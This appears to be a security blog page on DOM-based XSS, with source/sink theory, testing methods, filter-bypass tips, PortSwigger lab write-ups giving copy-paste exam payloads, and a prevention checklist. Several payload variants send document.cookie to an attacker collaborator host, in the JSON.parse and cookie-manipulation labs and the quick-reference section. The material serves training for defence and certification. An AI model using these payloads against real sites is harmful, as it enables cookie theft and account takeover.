---
title: "DOM Based Vulnerabilities"
date: 2026-12-09
draft: false
description: "Theory, testing methodology, bypass techniques and PortSwigger DOM Based Vulnerabilities lab write-ups."
tags:
  - DOM
  - web
  - owasp
  - labs
categories:
  - methodology
---

## Understanding the DOM

The **Document Object Model (DOM)** is a programming interface for web documents. It represents the page structure as a tree of objects, allowing JavaScript to dynamically access and manipulate content, structure, and style. In the context of security, **DOM-based vulnerabilities** occur when client-side JavaScript takes attacker-controllable data (a *source*) and passes it to a dangerous function or property (a *sink*) without proper validation or sanitization.

Unlike reflected or stored XSS, the malicious payload in DOM-based vulnerabilities **never reaches the server** — the entire attack happens in the victim's browser. This makes traditional server-side WAFs and input validation ineffective against these attacks.

### Key Concepts

| Term | Description |
|------|-------------|
| **Source** | Input controlled by the attacker (e.g., `location.hash`, `location.search`, `document.referrer`, `window.name`, `postMessage` data, `document.cookie`, `localStorage`) |
| **Sink** | Dangerous function/property that executes or renders data (e.g., `innerHTML`, `document.write`, `eval`, `setTimeout`, `location.href`, `element.src`, `postMessage`) |
| **Propagation** | The path data takes from source to sink through variables, function calls, and DOM operations |

### Common Sources

```javascript
// URL-based sources
location.hash           // #payload
location.search         // ?param=payload
location.href           // Full URL
document.URL            // Full URL
document.documentURI    // Full URL
document.referrer       // Referrer header
window.name             // Window name property

// Storage sources
localStorage.getItem('key')
sessionStorage.getItem('key')
document.cookie

// Cross-document messaging
event.data              // postMessage data
```

### Common Sinks

```javascript
// Execution sinks
eval()
setTimeout()
setInterval()
Function()
new Function()

// DOM manipulation sinks
element.innerHTML = data
element.outerHTML = data
document.write(data)
document.writeln(data)
element.insertAdjacentHTML(position, data)

// Navigation sinks
location.href = data
location.assign(data)
location.replace(data)
window.open(data)

// Script injection
element.src = data
element.href = data

// Messaging
targetWindow.postMessage(data, '*')
```

---

## Testing Methodology for DOM-Based Vulnerabilities

### Automated Tools

| Tool | Description | Best For |
|------|-------------|----------|
| **DOM Invader** (Burp Suite built-in) | Browser extension that automatically identifies sources, sinks, and propagation paths | Quick identification during manual testing |
| **DOM XSS Scanner** (Burp Scanner) | Automated scanner that crawls and analyzes client-side code | Comprehensive coverage in CI/CD |
| **Static Analysis** (ESLint + security plugins) | Analyzes JavaScript source for dangerous patterns | Code review, pre-commit hooks |
| **Client-Side Template Injection (CSTI) detectors** | Specialized scanners for AngularJS, Vue.js, etc. | Framework-specific vulnerabilities |

### Manual Testing Workflow (BSCP Exam Optimized)

If you **cannot use DOM Invader** (e.g., restricted exam environment), follow this fastest manual approach:

#### 1. Identify All Sources
```bash
# In DevTools Console, search for sources:
location.hash
location.search
location.href
document.referrer
window.name
document.cookie
localStorage
sessionStorage
```

#### 2. Trace Data Flow with Breakpoints
- Open **Sources** tab in DevTools
- Set **DOM breakpoints** on suspicious elements: *Subtree modifications*, *Attribute modifications*
- Set **XHR/fetch breakpoints** to catch dynamic requests
- Search for sinks in code: `innerHTML`, `write`, `eval`, `location`, `postMessage`

#### 3. Search for Dangerous Patterns
```javascript
// In DevTools Console - search all scripts:
document.querySelectorAll('script').forEach(s => console.log(s.textContent))
// Then grep for:
/eval|innerHTML|document\.write|location\.href|postMessage|setTimeout|Function/
```

#### 4. Test Each Source → Sink Path
- Inject a unique marker: `"><img src=x onerror=alert(1)>`
- Observe if it executes in the sink context
- Check if encoding/filters are applied

#### 5. Exploit Server Delivery
For `postMessage` and cross-origin attacks, host exploit on PortSwigger's exploit server:
```html
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('PAYLOAD','*')">
```

---

## Real-World Tips and Tricks

| Scenario | Technique |
|----------|-----------|
| **WAF filters `<script>`** | Use event handlers: `<img src=x onerror=alert(1)>` |
| **Angle brackets encoded** | Break out of attribute: `\" onfocus=alert(1) autofocus` |
| **Single quotes escaped** | Use backticks: `` `alert(1)` `` or supply your own backslash: `\';alert(1);//` |
| **CSP blocks inline scripts** | Use `javascript:` URLs, dangling markup, or allowed tags (`<svg>`, `<iframe>`) |
| **`postMessage` origin check** | Use `'*'` wildcard or match the exact target origin |
| **JSON.parse sink** | Craft valid JSON with dangerous values: `{"type":"load-channel","url":"javascript:print()"}` |
| **Hash-based DOM XSS** | Change hash after load: `<iframe src="TARGET#" onload="this.src+='<img src=x onerror=print()>'">` |

---

## PortSwigger Labs

### Lab: DOM XSS using web messages

**Goal:** Use the exploit server to post a message to the target site that causes the `print()` function to be called.

**Analysis:**

The page contains a `message` event listener that directly writes `e.data` into `innerHTML` without validation:

```javascript
<script>
window.addEventListener('message', function(e) {
    document.getElementById('ads').innerHTML = e.data;
})
</script>
```

**Vulnerability:** The sink `innerHTML` receives attacker-controlled `e.data` from any origin (no origin verification). An attacker can send a malicious `postMessage` containing HTML with an event handler.

**Exploitation:**

```html
<iframe src="https://0a3800640440501b80700378000f0096.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')">
```

**How the payload works:**
1. The iframe loads the target page
2. On `onload`, it sends a `postMessage` with payload `<img src=x onerror=print()>`
3. The target's event listener receives `e.data` and sets `innerHTML`
4. The browser parses the `<img>` tag, fails to load `x`, triggers `onerror`, executes `print()`

---

**Exam Payload (copy-paste ready):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')">
```

**Variants for different sinks:**
```html
<!-- If innerHTML is filtered but src is allowed -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')">

<!-- Using SVG for alternative execution -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<svg onload=print()>','*')">
```

---

### Lab: DOM XSS using web messages and a JavaScript URL

**Goal:** Construct an HTML page on the exploit server that exploits this vulnerability and calls the `print()` function.

**Analysis:**

```javascript
<script>
window.addEventListener('message', function(e) {
    var url = e.data;
    if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
        location.href = url;
    }
}, false);
</script>
```

**Vulnerability:** The code checks for `http:` or `https:` in the message data but **does not validate the full URL scheme**. A `javascript:` URL containing `http:` as a substring (e.g., via comment) bypasses the check.

**Exploitation:**

```html
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

**How the payload works:**
1. Payload: `javascript:print()//http:` — the `//http:` satisfies the `indexOf('http:')` check
2. The `//` comments out the rest of the line in JavaScript context
3. `location.href = 'javascript:print()//http:'` executes the `javascript:` pseudo-protocol
4. `print()` is called in the target's origin

---

**Exam Payload (copy-paste ready):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

**Alternative bypasses:**
```html
<!-- Using https: instead -->
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//https:','*')">

<!-- URL-encoded for delivery via location= -->
<script>
location = 'https://exploit-YOUR-ID.exploit-server.net/exploit?payload=<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage(%27javascript:print()//http:%27,%27*%27)">';
</script>
```

---

### Lab: DOM XSS using web messages and JSON.parse

**Goal:** Construct an HTML page on the exploit server that exploits this vulnerability and calls the `print()` function.

**Analysis:**

```javascript
<script>
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'), ACMEplayer = {element: iframe}, d;
    document.body.appendChild(iframe);
    try {
        d = JSON.parse(e.data);
    } catch(e) {
        return;
    }
    switch(d.type) {
        case "page-load":
            ACMEplayer.element.scrollIntoView();
            break;
        case "load-channel":
            ACMEplayer.element.src = d.url;
            break;
        case "player-height-changed":
            ACMEplayer.element.style.width = d.width + "px";
            ACMEplayer.element.style.height = d.height + "px";
            break;
    }
}, false);
</script>
```

**Vulnerability:** The `load-channel` case assigns `d.url` directly to `iframe.src` without validation. If `d.url` is a `javascript:` URL, it executes when the iframe loads.

**Exploitation:**

```html
<iframe name="ch" src="https://TARGET/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:print()"}', '*');
  }
</script>
```

**How the payload works:**
1. Creates an iframe pointing to the target
2. On load, sends a `postMessage` with valid JSON: `{"type":"load-channel","url":"javascript:print()"}`
3. Target parses JSON, matches `type: "load-channel"`, sets `iframe.src = "javascript:print()"`
4. The `javascript:` URL executes `print()` in the target's origin

---

**Exam Payload (copy-paste ready):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:print()"}', '*');
  }
</script>
```

**Alternative with exfiltration:**
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"></iframe>
<script>
  onload = function() {
    frames[0].postMessage('{"type":"load-channel","url":"javascript:document.location=\'https://YOUR-COLLABORATOR.oastify.com/?c=\'+document.cookie"}', '*');
  }
</script>
```

---

### Lab: DOM-based open redirection

**Goal:** Exploit this vulnerability and redirect the victim to the exploit server.

**Analysis:**

```html
<a href='#' onclick='returnUrl = /url=(https?:\/\/.+)/.exec(location); if(returnUrl)location.href = returnUrl[1];else location.href = "/"'>Back to Blog</a>
```

**Vulnerability:** The regex `/url=(https?:\/\/.+)/` extracts everything after `url=` in the current URL and uses it as the redirect target. No validation of the destination domain.

**Exploitation:**

```http
https://TARGET/post?postId=4&url=https://EXPLOIT-SERVER/
```

**How the payload works:**
1. Victim visits the crafted URL with `url=https://EXPLOIT-SERVER/`
2. The regex captures `https://EXPLOIT-SERVER/` as `returnUrl[1]`
3. When victim clicks "Back to Blog", `location.href` is set to the attacker's server
4. Attacker can host a phishing page or chain with other vulnerabilities

---

**Exam Payload (copy-paste ready):**

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/
```

**Variants:**
```text
# Using hash for client-side only (no server log)
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4#url=https://exploit-YOUR-ID.exploit-server.net/

# Chained with XSS on exploit server
https://YOUR-LAB-ID.web-security-academy.net/post?postId=4&url=https://exploit-YOUR-ID.exploit-server.net/?xss=<script>alert(1)</script>
```

---

### Lab: DOM-based cookie manipulation

**Goal:** Inject a cookie that will cause XSS on a different page and call the `print()` function. Use the exploit server to direct the victim to the correct pages.

**Analysis:**

```html
<script>
   document.cookie = 'lastViewedProduct=' + window.location + '; SameSite=None; Secure'
</script>
<div class="is-linkback">
<a href="/">Return to list</a>
</div>
```

**Vulnerability:** The full `window.location` (including query string and fragment) is written into a cookie value. Later, another page reads this cookie and reflects it unsanitized into the DOM (typically via `innerHTML` or `document.write`).

**Exploitation:**

```html
<iframe src="https://TARGET/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://TARGET/';window.x=1;">
```

**How the payload works:**
1. First iframe loads `/product?productId=1&'><script>print()</script>`
2. The vulnerable script sets cookie: `lastViewedProduct=https://TARGET/product?productId=1&'><script>print()</script>`
3. `onload` redirects to the home page (`/`) to trigger the second page
4. The second page reads the cookie and reflects it unsanitized → XSS executes

**Alternative payload (from lab instance):**

```html
<iframe src="https://0ac0009804f06aad8017bd2500b7005f.web-security-academy.net/product?productId=2&'><script>print()</script>" onload="if(!window.x)this.src='https://0ac0009804f06aad8017bd2500b7005f.web-security-academy.net/';window.x=1;">
```

---

**Exam Payload (copy-paste ready):**

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

**With cookie exfiltration:**
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net/';window.x=1;">
```

---

## Additional DOM-Based Vulnerability Labs (Quick Reference)

### Lab: DOM XSS in `document.write` sink using `location.search`

**Payload:** `"><script>alert(1)</script>`
**Exam:** `"><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>`

### Lab: DOM XSS in `innerHTML` sink using `location.search`

**Payload:** `<img src=1 onerror=alert(1)>`
**Exam:** `<img src=1 onerror="window.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie">`

### Lab: DOM XSS in jQuery `anchor href` attribute sink using `location.search`

**Payload:** `javascript:alert(document.cookie)`
**Exam:** `javascript:document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie`

### Lab: DOM XSS in jQuery selector sink using `hashchange` event

**Payload:** `<iframe src="https://TARGET/#" onload="this.src+='<img src=1 onerror=print()>'">`
**Exam:** `<iframe src="https://TARGET/#" onload="document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie">`

---

## BSCP Exam Quick Reference Card

| Lab Type | Key Technique | Payload Pattern |
|----------|---------------|-----------------|
| `postMessage` + `innerHTML` | Send HTML via `postMessage` | `<iframe onload="postMessage('<img src=x onerror=print()>')">` |
| `postMessage` + `location.href` | `javascript:` URL with comment bypass | `postMessage('javascript:print()//http:')` |
| `postMessage` + `JSON.parse` | Valid JSON with `javascript:` URL | `postMessage('{"type":"load-channel","url":"javascript:print()"}')` |
| Open Redirect | Regex extraction from URL | `?url=https://evil.com` |
| Cookie Manipulation | Inject payload in URL → cookie → reflected | Two-step iframe: inject → redirect |

---

## Prevention Checklist

- [ ] **Validate all sources** — Never trust `location`, `referrer`, `postMessage.data`, storage APIs
- [ ] **Verify `postMessage` origin** — Always check `event.origin` against an allow-list
- [ ] **Use safe sinks** — Prefer `textContent`, `innerText`, `setAttribute()` over `innerHTML`
- [ ] **Sanitize before rendering** — Use DOMPurify or similar for any HTML insertion
- [ ] **Avoid `eval()` and `Function()`** — Use `JSON.parse()` for data, avoid dynamic code
- [ ] **Set CSP** — `script-src 'self'` blocks inline scripts and `javascript:` URLs
- [ ] **Use `SameSite` cookies** — Prevents cookie injection via cross-site requests
- [ ] **Validate redirect URLs** — Allow-list destinations, never trust user-supplied URLs

---
